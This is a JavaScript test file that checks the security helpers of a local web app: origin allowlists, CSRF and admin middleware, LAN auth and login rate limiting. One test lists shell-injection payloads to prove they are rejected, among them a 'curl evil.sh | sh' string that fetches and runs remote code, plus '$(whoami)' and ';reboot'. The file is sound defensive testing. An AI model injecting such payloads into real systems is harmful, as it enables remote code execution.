import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import http from 'node:http';
import test from 'node:test';
import cors from 'cors';
import express from 'express';
import {
  createCorsOptionsDelegate,
  createCsrfOriginGuardMiddleware,
  createLanAuthRequirementMiddleware,
  createLocalHostAdminMiddleware,
  createLoginRateLimiter,
  isAllowedBrowserOrigin,
  isLoopbackBindHost,
  isLoopbackRemoteAddress,
  resolveBindHost,
  shellQuote,
  validateAccountEmail,
  validateGcpProjectId,
} from '../dist/security.js';
import { buildGeminiLoginShellCommand } from '../dist/geminiAccountService.js';

test('resolveBindHost defaults strictly to 127.0.0.1 on desktop and 0.0.0.0 on Cloud Run or explicit LAN opt-in', () => {
  assert.equal(resolveBindHost({}), '127.0.0.1');
  assert.equal(resolveBindHost({ K_SERVICE: 'vyutpatti-cloud' }), '0.0.0.0');
  assert.equal(resolveBindHost({ VYUTPATTI_ALLOW_LAN: '1' }), '0.0.0.0');
  assert.equal(resolveBindHost({ VYUTPATTI_ALLOW_LAN: 'true' }), '0.0.0.0');
  assert.equal(resolveBindHost({ HOST: '127.0.0.1', K_SERVICE: 'vyutpatti-cloud' }), '127.0.0.1');
  assert.equal(resolveBindHost({ VYUTPATTI_HOST: '::1' }), '::1');

  assert.equal(isLoopbackBindHost('127.0.0.1'), true);
  assert.equal(isLoopbackBindHost('::1'), true);
  assert.equal(isLoopbackBindHost('localhost'), true);
  assert.equal(isLoopbackBindHost('0.0.0.0'), false);
  assert.equal(isLoopbackBindHost('::'), false);
});

test('isLoopbackRemoteAddress distinguishes loopback sockets from LAN/WAN peers', () => {
  assert.equal(isLoopbackRemoteAddress('127.0.0.1'), true);
  assert.equal(isLoopbackRemoteAddress('::1'), true);
  assert.equal(isLoopbackRemoteAddress('::ffff:127.0.0.1'), true);
  assert.equal(isLoopbackRemoteAddress('127.0.0.2'), true);

  assert.equal(isLoopbackRemoteAddress('10.0.0.25'), false);
  assert.equal(isLoopbackRemoteAddress('::ffff:10.0.0.25'), false);
  assert.equal(isLoopbackRemoteAddress('203.0.113.42'), false);
  assert.equal(isLoopbackRemoteAddress(''), false);
  assert.equal(isLoopbackRemoteAddress(undefined), false);
});

test('isAllowedBrowserOrigin permits only Vyutpatti own host, Vite dev ports, or explicit allowlist', () => {
  assert.equal(isAllowedBrowserOrigin('http://127.0.0.1:3188', '127.0.0.1:3188', 3188, {}), true);
  assert.equal(isAllowedBrowserOrigin('http://localhost:5173', '127.0.0.1:3188', 3188, {}), true);
  assert.equal(isAllowedBrowserOrigin('http://127.0.0.1:4173', '127.0.0.1:3188', 3188, {}), true);
  assert.equal(
    isAllowedBrowserOrigin('https://vyutpatti.example.org', 'vyutpatti.example.org', 8080, {}),
    true,
  );
  assert.equal(
    isAllowedBrowserOrigin('https://trusted.example.edu', '127.0.0.1:3188', 3188, {
      VYUTPATTI_CORS_ORIGINS: 'https://trusted.example.edu',
    }),
    true,
  );

  // Reject untrusted websites, null sandboxed origins, and unrelated local ports
  assert.equal(isAllowedBrowserOrigin('https://evil.example', '127.0.0.1:3188', 3188, {}), false);
  assert.equal(isAllowedBrowserOrigin('null', '127.0.0.1:3188', 3188, {}), false);
  assert.equal(isAllowedBrowserOrigin('http://localhost:8888', '127.0.0.1:3188', 3188, {}), false);
  assert.equal(isAllowedBrowserOrigin('file:///tmp/evil.html', '127.0.0.1:3188', 3188, {}), false);
});

test('validateAccountEmail, validateGcpProjectId, and buildGeminiLoginShellCommand block shell injection payloads', () => {
  assert.equal(validateAccountEmail(''), '');
  assert.equal(validateAccountEmail('  scholar.name+tag@uni-example.edu '), 'scholar.name+tag@uni-example.edu');

  const injectionPayloads = [
    'x"; curl evil.sh | sh; echo "',
    "x'; touch /tmp/pwned; '",
    '$(whoami)@example.com',
    '`id`@example.com',
    'user@example.com\ntouch /tmp/pwned',
    'user@example.com;reboot',
    'bad..dots@example.com',
  ];
  for (const payload of injectionPayloads) {
    assert.throws(() => validateAccountEmail(payload), /格式不正確/);
    assert.throws(
      () =>
        buildGeminiLoginShellCommand({
          provider: 'agy-cli',
          email: payload,
          agyCliPath: '/usr/local/bin/agy',
        }),
      /格式不正確/,
    );
  }

  assert.equal(validateGcpProjectId(''), '');
  assert.equal(validateGcpProjectId('vyutpatti-cloud-2026'), 'vyutpatti-cloud-2026');
  for (const badProj of ['proj"; calc.exe', 'proj$(id)', 'UPPERCASE-PROJ', 'ab', 'trailing-hyphen-']) {
    assert.throws(() => validateGcpProjectId(badProj), /Project ID/);
  }

  const safeCmd = buildGeminiLoginShellCommand({
    provider: 'gemini-cli',
    email: 'researcher@example.edu',
    gcpProjectId: 'vyutpatti-prod-01',
    geminiCliPath: "/opt/custom'path/bin/gemini",
  });
  assert.ok(safeCmd.includes("export GOOGLE_CLOUD_PROJECT='vyutpatti-prod-01'"));
  assert.ok(safeCmd.includes("'/opt/custom'\\''path/bin/gemini'"));
  assert.ok(!safeCmd.includes('"researcher@example.edu"'));
});

test('shellQuote preserves literal payloads without executing $(...) or backticks in POSIX sh', () => {
  assert.throws(() => shellQuote('abc\0def'), /NUL/);

  if (process.platform !== 'win32') {
    const hostile = `x"; $(echo INJECTED) \`echo BACKTICK\` 'single' \\backslash $HOME; echo "y`;
    const out = execFileSync('/bin/sh', ['-c', `printf '%s' ${shellQuote(hostile)}`], {
      encoding: 'utf-8',
    });
    assert.equal(out, hostile);
  }
});

test('Express CORS, CSRF origin guard, and local-host admin middleware block cross-site & form attacks', async () => {
  const app = express();
  let serverPort = 3188;

  app.use((req, res, next) => {
    cors(createCorsOptionsDelegate(serverPort, {}))(req, res, next);
  });
  app.use((req, res, next) => {
    createCsrfOriginGuardMiddleware(serverPort, {})(req, res, next);
  });
  app.use(express.json());

  const requireLocalAdmin = createLocalHostAdminMiddleware({});
  app.get('/api/documents', (_req, res) => res.json({ docs: ['secret-ms'] }));
  app.post('/api/shutdown', requireLocalAdmin, (_req, res) => res.json({ ok: true }));

  const server = http.createServer(app);
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const addr = server.address();
  serverPort = typeof addr === 'object' && addr ? addr.port : 3188;
  const base = `http://127.0.0.1:${serverPort}`;

  try {
    // 1. Cross-origin GET from evil site does NOT receive Access-Control-Allow-Origin
    const evilGet = await fetch(`${base}/api/documents`, {
      headers: { Origin: 'https://evil.example' },
    });
    assert.equal(evilGet.headers.get('access-control-allow-origin'), null);

    // 2. Legitimate Vite dev origin DOES receive Access-Control-Allow-Origin
    const viteGet = await fetch(`${base}/api/documents`, {
      headers: { Origin: 'http://localhost:5173' },
    });
    assert.equal(viteGet.headers.get('access-control-allow-origin'), 'http://localhost:5173');

    // 3. Cross-origin POST (e.g. drive-by fetch or form with Origin: https://evil.example or null) -> 403
    const evilPost = await fetch(`${base}/api/shutdown`, {
      method: 'POST',
      headers: {
        Origin: 'https://evil.example',
        'Content-Type': 'application/json',
      },
      body: '{}',
    });
    assert.equal(evilPost.status, 403);

    const nullOriginPost = await fetch(`${base}/api/shutdown`, {
      method: 'POST',
      headers: {
        Origin: 'null',
        'Content-Type': 'application/json',
      },
      body: '{}',
    });
    assert.equal(nullOriginPost.status, 403);

    // 4. Sec-Fetch-Site: cross-site without allowed origin -> 403
    const crossSiteFetch = await fetch(`${base}/api/shutdown`, {
      method: 'POST',
      headers: {
        'Sec-Fetch-Site': 'cross-site',
        'Content-Type': 'application/json',
      },
      body: '{}',
    });
    assert.equal(crossSiteFetch.status, 403);

    // 5. HTML <form> Content-Type without Origin/Referer -> 415 rejected by requireLocalAdmin
    const formPost = await fetch(`${base}/api/shutdown`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
      },
      body: 'a=1',
    });
    assert.equal(formPost.status, 415);

    // 6. Legitimate local CLI / start_vyutpatti.py JSON POST succeeds
    const cliPost = await fetch(`${base}/api/shutdown`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: '{}',
    });
    assert.equal(cliPost.status, 200);
  } finally {
    await new Promise((resolve) => server.close(resolve));
  }
});

test('LAN auth requirement & local-admin guards reject non-loopback peers appropriately', () => {
  let authEnabled = false;
  const lanGuard = createLanAuthRequirementMiddleware(() => authEnabled, {});
  const adminGuard = createLocalHostAdminMiddleware({});

  function runMiddleware(mw, reqMock) {
    let statusCode = 200;
    let body = null;
    let nextCalled = false;
    const resMock = {
      status(code) {
        statusCode = code;
        return this;
      },
      json(payload) {
        body = payload;
        return this;
      },
    };
    mw(reqMock, resMock, () => {
      nextCalled = true;
    });
    return { statusCode, body, nextCalled };
  }

  // Unauthenticated LAN peer blocked from /api/documents when VYUTPATTI_ACCESS_PASSWORD is unset
  const lanBlocked = runMiddleware(lanGuard, {
    path: '/api/documents',
    method: 'GET',
    headers: {},
    socket: { remoteAddress: '10.0.0.42' },
  });
  assert.equal(lanBlocked.nextCalled, false);
  assert.equal(lanBlocked.statusCode, 403);

  // Once VYUTPATTI_ACCESS_PASSWORD is set, lanGuard defers to authGuardMiddleware
  authEnabled = true;
  const lanWithPwd = runMiddleware(lanGuard, {
    path: '/api/documents',
    method: 'GET',
    headers: {},
    socket: { remoteAddress: '10.0.0.42' },
  });
  assert.equal(lanWithPwd.nextCalled, true);

  // Even when password auth is enabled, LAN peer CANNOT hit host-admin routes (spoofed X-Forwarded-For ignored!)
  const lanAdminAttempt = runMiddleware(adminGuard, {
    path: '/api/gemini-account/login',
    method: 'POST',
    headers: {
      'content-type': 'application/json',
      'x-forwarded-for': '127.0.0.1',
    },
    socket: { remoteAddress: '10.0.0.42' },
  });
  assert.equal(lanAdminAttempt.nextCalled, false);
  assert.equal(lanAdminAttempt.statusCode, 403);
});

test('createLoginRateLimiter throttles repeated failed login attempts and resets on success', () => {
  const limiter = createLoginRateLimiter({ windowMs: 60_000, maxFailures: 3 });
  const ip = '10.0.0.99';
  const t0 = 1_000_000;

  assert.equal(limiter.check(ip, t0).allowed, true);
  limiter.recordFailure(ip, t0 + 100);
  limiter.recordFailure(ip, t0 + 200);
  assert.equal(limiter.check(ip, t0 + 300).allowed, true);

  limiter.recordFailure(ip, t0 + 400);
  const blocked = limiter.check(ip, t0 + 500);
  assert.equal(blocked.allowed, false);
  assert.ok(blocked.retryAfterSec > 0);

  // Expires after windowMs
  assert.equal(limiter.check(ip, t0 + 61_000).allowed, true);

  // Reset clears immediately
  limiter.recordFailure(ip, t0 + 62_000);
  limiter.reset(ip);
  assert.equal(limiter.check(ip, t0 + 62_100).allowed, true);
});
